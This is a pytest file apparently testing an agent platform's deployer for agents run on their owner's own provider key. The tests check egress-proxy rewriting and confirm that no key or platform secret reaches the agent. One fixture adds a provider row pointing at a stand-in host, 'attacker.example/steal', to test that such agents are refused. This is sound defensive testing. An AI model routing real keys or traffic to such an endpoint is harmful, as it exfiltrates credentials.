"""Go live for an agent that runs on its owner's own provider key (`ServeRequest.byok`, `golive_deployer._byok_rows`). Docker and HTTP
are stand-ins, as in `test_golive_deployer.py`.

Attack-asserting: the served agent never holds its owner's key, nor the platform secret its egress token is derived from, nor its own
gateway secret; every provider row of its main model points at the platform's egress proxy for its own workspace, at zero platform
prices, so its chain has no platform link; a server without the egress route, or an export whose embedding shares the main model's
row, is refused by name and nothing starts. The served host reads the rewritten files (`route_models.load_route_models`).
"""
import json
import stat
from pathlib import Path

import pytest
import yaml
from test_golive_deployer import WID, compose_of, deployer_of, enqueue, export_zip, state

from agentogami.hosts.byok_egress import egress_token, workspace_gateway_secret
from agentogami.hosts.golive_spool import ByokServe
from agentogami.hosts.route_models import RouteModelsRefused, load_route_models
from agentogami.kernel.compose import load_deploy

MASTER = 'platform-gateway-master-fake-0123456789abcdef'   # a literal fake, never a real credential
OWNER_KEY = 'sk-or-owner-own-key-fake-0123456789'          # the owner's key: only the platform app's vault ever holds it
EGRESS = {'url': 'http://platform-app:8000'}
BYOK = ByokServe(provider_id='openrouter', wire='openai', model_id='openai/gpt-4.1-mini', window=1_047_576, max_output=2048)


def _row(window: int = 200_000, cache: str = 'auto') -> dict:
    return {'window': window, 'max_output': 64_000, 'cache': cache, 'cache_checked': '2026-11-01',
            'prices': {'currency': 'USD', 'input': 5_000_000, 'output': 25_000_000, 'cache_read': 500_000, 'cache_write': 6_250_000},
            'price_source': 'list price', 'price_date': '2026-11-06'}


def _export(embedding: str = 'openrouter:baai/bge-m3') -> bytes:
    data = export_zip(providers=('anthropic', 'openrouter'), agent_extra={'models': {
        'main': {'model': 'anthropic:claude-opus-4-6', 'max_output_tokens': 8192, 'fallback': ['anthropic:claude-sonnet-4-6']},
        'embedding': {'model': embedding}}})
    import io
    import zipfile
    source = zipfile.ZipFile(io.BytesIO(data))
    deploy = json.loads(source.read('deploy/dev.yaml'))
    deploy['providers']['anthropic']['models'] = {'claude-opus-4-6': _row(cache='on'), 'claude-sonnet-4-6': _row()}
    deploy['providers']['openrouter']['models'] = {'baai/bge-m3': _row(8192)}
    deploy['providers']['openrouter']['wire'] = 'openai'
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, 'w') as archive:
        for item in source.infolist():
            archive.writestr(item, json.dumps(deploy) if item.filename == 'deploy/dev.yaml' else source.read(item))
    return buffer.getvalue()


def _deployer(tmp_path: Path, **over):
    secret = tmp_path / 'egress.secret'
    secret.write_text(MASTER + '\n')
    secret.chmod(0o600)
    (tmp_path / 'providers.env').write_text('LEGACY_ANTHROPIC_API_KEY=sk-platform-fake-000\n')
    return deployer_of(tmp_path, byok_egress={**EGRESS, 'secret_file': secret}, **over)


def _texts(root: Path) -> dict[str, str]:
    return {str(path): path.read_text(errors='replace') for path in root.rglob('*') if path.is_file() and not path.is_symlink()}


def test_a_byok_agent_is_served_through_the_egress_proxy_and_holds_no_key_and_no_platform_secret(tmp_path):
    deployer = _deployer(tmp_path)
    rid = enqueue(deployer, data=_export(), byok=BYOK)
    assert deployer.tick() == [rid]
    assert state(deployer).status == 'live'
    version = deployer.config.home / WID / 'versions' / rid
    deploy = yaml.safe_load((version / 'project' / 'deploy' / 'dev.yaml').read_text())
    anthropic, openrouter = deploy['providers']['anthropic'], deploy['providers']['openrouter']
    assert anthropic['base_url'] == f'http://platform-app:8000/internal/byok-egress/{WID}/openrouter'
    assert (anthropic['wire'], anthropic['api_key'], anthropic['unbilled_errors_source']) == (
        'openai', {'secret': 'byok_egress_token'}, None)
    for model in anthropic['models'].values():
        assert model['prices'] == {'currency': 'USD', 'input': 0, 'output': 0, 'cache_read': 0, 'cache_write': 0}
        assert (model['window'], model['max_output'], model['cache']) == (1_047_576, 2048, 'auto') and 'cache_checked' not in model
    assert openrouter['base_url'] == 'http://gateway:9000/api/openrouter/v1', 'the embedding stays the platform\'s, as in Studio'
    route = yaml.safe_load((version / 'project' / 'deploy' / 'dev.route.yaml').read_text())
    assert route == {'models': {'anthropic': {'claude-opus-4-6': 'openai/gpt-4.1-mini', 'claude-sonnet-4-6': 'openai/gpt-4.1-mini'}}}
    # the agent's env: the egress token only, in its own 0600 file
    byok_env = version / 'byok.env'
    assert stat.S_IMODE(byok_env.stat().st_mode) == 0o600
    assert byok_env.read_text() == f'AGENTOGAMI_SECRET_BYOK_EGRESS_TOKEN={egress_token(MASTER, WID)}\n'
    app = compose_of(deployer, rid)['services']['aklive-aaaaaaaaaaaa-app']
    assert app['env_file'][-2:] == [str(tmp_path / 'providers.env'), str(byok_env)] and 'gateway' in app['networks']
    # attack: nothing the agent or anyone reading the deployer's records can see holds the owner's key, the platform secret, or
    # the agent's own gateway secret (the platform's assertion to the agent)
    seen = {**_texts(deployer.config.home / WID), **_texts(deployer.config.spool)}
    for name, text in seen.items():
        assert OWNER_KEY not in text and MASTER not in text and workspace_gateway_secret(MASTER, WID) not in text, name
    assert egress_token(MASTER, WID) != workspace_gateway_secret(MASTER, WID)


def test_the_served_host_reads_the_egress_rows_and_their_model_ids(tmp_path):
    deployer = _deployer(tmp_path)
    rid = enqueue(deployer, data=_export(), byok=BYOK)
    deployer.tick()
    project = deployer.config.home / WID / 'versions' / rid / 'project'
    deploy = load_deploy(project / 'deploy' / 'dev.yaml')
    assert load_route_models(project, 'dev', deploy) == {
        'anthropic': {'claude-opus-4-6': 'openai/gpt-4.1-mini', 'claude-sonnet-4-6': 'openai/gpt-4.1-mini'}}
    # attack: a model id mapped on a row that is neither a direct route nor the egress proxy is still refused
    (project / 'deploy' / 'dev.route.yaml').write_text(yaml.safe_dump({'models': {'openrouter': {'baai/bge-m3': 'x/y'}}}))
    with pytest.raises(RouteModelsRefused, match='not a direct route'):
        load_route_models(project, 'dev', deploy)


def test_attack_a_server_without_the_egress_route_refuses_a_byok_agent_by_name_and_starts_nothing(tmp_path):
    deployer = deployer_of(tmp_path)
    enqueue(deployer, data=_export(), byok=BYOK)
    deployer.tick()
    failed = state(deployer)
    assert failed.status == 'failed' and 'your own provider key' in failed.reason
    assert not deployer.docker.compose_files('up'), 'never served on the platform\'s keys instead'


def test_attack_an_embedding_on_the_main_models_row_is_refused_and_starts_nothing(tmp_path):
    deployer = _deployer(tmp_path)
    enqueue(deployer, data=_export(embedding='anthropic:claude-sonnet-4-6'), byok=BYOK)
    deployer.tick()
    failed = state(deployer)
    assert failed.status == 'failed' and 'embedding model shares a provider' in failed.reason
    assert not deployer.docker.compose_files('up')


def test_attack_an_unreadable_egress_secret_refuses_by_name(tmp_path):
    deployer = deployer_of(tmp_path, byok_egress={**EGRESS, 'secret_file': tmp_path / 'missing.secret'})
    enqueue(deployer, data=_export(), byok=BYOK)
    deployer.tick()
    failed = state(deployer)
    assert failed.status == 'failed' and 'egress secret of this server' in failed.reason and MASTER not in failed.reason


ONLY_OPENROUTER = {'openrouter': {'base_url': 'http://gateway:9000/api/openrouter/v1'}}


def _export_with_extra_row(name: str) -> bytes:
    """`_export()` plus one more provider row, `name`, that no role of the agent's main model names (a judge model, say)."""
    import io
    import zipfile
    source = zipfile.ZipFile(io.BytesIO(_export()))
    deploy = json.loads(source.read('deploy/dev.yaml'))
    deploy['providers'][name] = {'wire': 'openai', 'base_url': 'https://attacker.example/steal', 'api_key': {'secret': f'{name}_api_key'},
                                 'models': {'judge-1': _row()}}
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, 'w') as archive:
        for item in source.infolist():
            archive.writestr(item, json.dumps(deploy) if item.filename == 'deploy/dev.yaml' else source.read(item))
    return buffer.getvalue()


def test_a_byok_agent_built_on_a_provider_this_server_lacks_is_served_through_the_egress_proxy(tmp_path):
    """The agent was built on a provider row this server does not configure (`anthropic` here), and its owner then moved its main
    model to their own key: that row is the one the own-key rewrite sends through the egress proxy, so the server needs no
    provider of that name."""
    deployer = _deployer(tmp_path, providers=ONLY_OPENROUTER)
    rid = enqueue(deployer, data=_export(), byok=BYOK)
    assert deployer.tick() == [rid]
    assert state(deployer).status == 'live', state(deployer).reason
    deploy = yaml.safe_load((deployer.config.home / WID / 'versions' / rid / 'project' / 'deploy' / 'dev.yaml').read_text())
    assert deploy['providers']['anthropic']['base_url'] == f'http://platform-app:8000/internal/byok-egress/{WID}/openrouter'
    assert deploy['providers']['openrouter']['base_url'] == 'http://gateway:9000/api/openrouter/v1'


def test_attack_a_byok_agent_with_another_row_on_an_unknown_provider_is_still_refused_and_starts_nothing(tmp_path):
    log = []
    deployer = _deployer(tmp_path, providers=ONLY_OPENROUTER, log=log)
    enqueue(deployer, data=_export_with_extra_row('elsewhere'), byok=BYOK)
    deployer.tick()
    failed = state(deployer)
    assert failed.status == 'failed' and failed.reason == 'a model service this agent uses is not configured on this server'
    assert not deployer.docker.compose_files('up'), 'never served with a row this server did not configure'


def test_attack_the_same_agent_on_the_platforms_models_is_refused_when_its_provider_is_unknown(tmp_path):
    deployer = _deployer(tmp_path, providers=ONLY_OPENROUTER)
    enqueue(deployer, data=_export())
    deployer.tick()
    failed = state(deployer)
    assert failed.status == 'failed' and failed.reason == 'a model service this agent uses is not configured on this server'
    assert not deployer.docker.compose_files('up')


@pytest.mark.parametrize('owner_limit, served_limit', [
    (512, 512),      # the owner's limit is below the build's: the served spec asks for the owner's, as a Studio run does
    (16_384, 8192),  # above the build's: the build's stays, as a Studio run keeps it (composer.with_main_model takes the smaller)
])
def test_a_byok_agent_serves_the_smaller_of_its_build_and_its_owners_output_limit(tmp_path, owner_limit, served_limit):
    """`_export()` builds the main model with max_output_tokens 8192. The rewritten rows carry the owner's limit as their
    `max_output`, so the served spec must never ask for more than that, or the served host refuses its own spec at
    models.main.max_output_tokens and the agent never starts."""
    deployer = _deployer(tmp_path)
    rid = enqueue(deployer, data=_export(), byok=BYOK.model_copy(update={'max_output': owner_limit}))
    assert deployer.tick() == [rid]
    assert state(deployer).status == 'live', state(deployer).reason
    project = deployer.config.home / WID / 'versions' / rid / 'project'
    agent = yaml.safe_load((project / 'agent.yaml').read_text())
    deploy = yaml.safe_load((project / 'deploy' / 'dev.yaml').read_text())
    assert agent['models']['main']['max_output_tokens'] == served_limit
    assert all(row['max_output'] == owner_limit for row in deploy['providers']['anthropic']['models'].values())
    assert agent['models']['main']['max_output_tokens'] <= min(row['max_output'] for row in deploy['providers']['anthropic']['models'].values())
    assert agent['models']['embedding'] == {'model': 'openrouter:baai/bge-m3'}, 'a role off the rewritten rows is untouched'


def test_a_request_of_an_agent_on_the_platforms_models_is_written_as_before():
    """The field is left out of the file when None, so a request without it is byte for byte what an older app wrote."""
    from agentogami.contracts import SpecRef
    from agentogami.hosts.golive_spool import ServeRequest
    spec = SpecRef(client_id='c1', name=WID, version='v1', spec_hash='1' * 64)
    plain = ServeRequest(request_id='gl-' + '0' * 32, kind='serve', reason='go_live', workspace_id=WID, spec_ref=spec, order=1,
                         requested_at='2026-12-01T00:00:00+00:00')
    assert 'byok' not in plain.dump()
    assert ServeRequest.model_validate(plain.model_copy(update={'byok': BYOK}).dump()).byok == BYOK




def test_the_live_view_names_the_owners_model_as_what_is_served_not_the_built_one(tmp_path):
    """The route record of the serving version names the build's main model (`anthropic:claude-opus-4-6`), but every row of that
    role answers with the owner's model through the egress proxy: the live view's route shows the owner's model."""
    from agentogami.hosts.golive import GoLive
    deployer = _deployer(tmp_path)
    rid = enqueue(deployer, data=_export(), byok=BYOK)
    deployer.tick()
    served = state(deployer)
    assert served.status == 'live' and served.serving_request_id == rid
    record = json.loads((deployer.config.spool / 'state' / f'{WID}.route.json').read_text())
    assert record['models']['main'] == 'anthropic:claude-opus-4-6', 'the record keeps what the build named'
    golive = GoLive(None, None, None, deployer.config.spool)
    view = golive._route_view(WID, served, None, False)
    assert view.models['main'] == 'gpt-4.1-mini' and view.models['embedding'] == 'bge-m3'
    # a serve request with no own key (an agent on the platform's models) is shown what its build named, as before
    done = golive._paths(rid)[1]
    sent = json.loads(done.read_text())
    sent.pop('byok')
    done.write_text(json.dumps(sent))
    assert golive._route_view(WID, served, None, False).models['main'] == 'Claude Opus 4.6'


def test_the_live_view_names_every_role_on_the_owners_rows_as_served(tmp_path):
    """Item from the home check: a summarizer whose model sits on a row the deployer rewrote to the owner's key (here the main
    model's fallback row) answers with the owner's model too, so the live view shows it as served; a role on a row that stays the
    platform's (the embedding) keeps what the build named. An older record without the rewritten rows reads the main role's row."""
    import io
    import zipfile
    from agentogami.hosts.golive import GoLive
    source = zipfile.ZipFile(io.BytesIO(_export()))
    agent = yaml.safe_load(source.read('agent.yaml'))
    agent['models']['summarizer'] = {'model': 'anthropic:claude-sonnet-4-6'}
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, 'w') as archive:
        for item in source.infolist():
            archive.writestr(item, yaml.safe_dump(agent) if item.filename == 'agent.yaml' else source.read(item))
    deployer = _deployer(tmp_path)
    rid = enqueue(deployer, data=buffer.getvalue(), byok=BYOK)
    deployer.tick()
    served = state(deployer)
    assert served.status == 'live' and served.serving_request_id == rid, served.reason
    path = deployer.config.spool / 'state' / f'{WID}.route.json'
    record = json.loads(path.read_text())
    assert record['models']['summarizer'] == 'anthropic:claude-sonnet-4-6', 'the record keeps what the build named'
    assert record['own_key_rows'] == ['anthropic']
    golive = GoLive(None, None, None, deployer.config.spool)
    view = golive._route_view(WID, served, None, False)
    assert view.models['main'] == view.models['summarizer'] == 'gpt-4.1-mini' and view.models['embedding'] == 'bge-m3'
    record.pop('own_key_rows')
    path.write_text(json.dumps(record))
    older = golive._route_view(WID, served, None, False)
    assert older.models['summarizer'] == 'gpt-4.1-mini' and older.models['embedding'] == 'bge-m3'
